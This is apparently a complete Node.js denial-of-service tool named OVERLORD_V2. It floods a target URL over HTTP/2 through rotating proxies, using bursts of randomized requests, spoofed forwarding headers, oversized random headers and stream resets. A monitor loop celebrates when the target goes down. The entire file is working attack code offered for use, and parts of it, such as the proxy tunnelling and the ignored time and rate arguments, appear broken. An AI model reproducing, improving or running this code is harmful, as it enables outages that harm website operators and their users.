const net = require("net");
const http2 = require("http2");
const tls = require("tls");
const cluster = require("cluster");
const crypto = require("crypto");
const fs = require("fs");
const os = require("os");

const target = process.argv[2];
const threads = os.cpus().length;
const proxyFile = process.argv[6]; // proxy.txt file

if (!target || !proxyFile) {
    console.log("Usage: node OVERLORD_V2.js [url] [time] [rps] [threads] [proxy.txt]");
    process.exit();
}

// Proxy Load karna
const proxies = fs.readFileSync(proxyFile, 'utf-8').toString().replace(/\r/g, '').split('\n').filter(Boolean);

if (cluster.isMaster) {
    console.log(`🔱 OVERLORD-V2 ACTIVE | Target: ${target}`);
    console.log(`Loaded ${proxies.length} Proxies. Scaling on ${threads} Cores...`);

    for (let i = 0; i < threads; i++) cluster.fork();

    // --- Live Server Status Monitor ---
    setInterval(() => {
        const check = net.connect(443, new URL(target).host, () => {
            console.log(`[${new Date().toLocaleTimeString()}] 🟢 STATUS: Server is UP (Processing Requests)`);
            check.destroy();
        });
        check.on('error', () => {
            console.log(`[${new Date().toLocaleTimeString()}] 🔴 STATUS: SERVER DOWN / TIMEOUT (Victory!)`);
        });
        check.setTimeout(2000, () => check.destroy());
    }, 5000);

    cluster.on("exit", () => cluster.fork());
} else {
    const parsed = new URL(target);

    const startAttack = () => {
        // Random Proxy uthana
        const proxy = proxies[Math.floor(Math.random() * proxies.length)].split(':');
        const proxyHost = proxy[0];
        const proxyPort = proxy[1];

        // SOCKS5/HTTP Proxy tunnel setup (Simplest form for performance)
        const socket = net.connect(proxyPort, proxyHost, () => {
            socket.setNoDelay(true);

            const tlsConn = tls.connect({
                socket: socket,
                servername: parsed.host,
                ALPNProtocols: ['h2'],
                rejectUnauthorized: false
            }, () => {
                const client = http2.connect(parsed.href, {
                    createConnection: () => tlsConn,
                    settings: { initialWindowSize: 2147483647, maxConcurrentStreams: 100000 }
                });

                client.on("connect", () => {
                    const flood = () => {
                        for (let i = 0; i < 400; i++) {
                            const req = client.request({
                                ":method": "GET",
                                ":path": parsed.pathname + "?" + crypto.randomBytes(10).toString('hex'),
                                "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/122.0.0.0",
                                "x-forwarded-for": proxyHost, // Proxy IP spoofing
                                "x-hpack-bomb": crypto.randomBytes(1024).toString('base64')
                            }, { weight: 255, exclusive: true });

                            req.on('stream', (stream) => {
                                stream.priority({ weight: 255, exclusive: true });
                                process.nextTick(() => stream.destroy(0x02));
                            });
                            req.end();
                        }
                        setImmediate(flood);
                    };
                    flood();
                });

                client.on("error", () => {
                    tlsConn.destroy();
                    socket.destroy();
                });
            });
        });
    };

    setInterval(startAttack, 50);
}
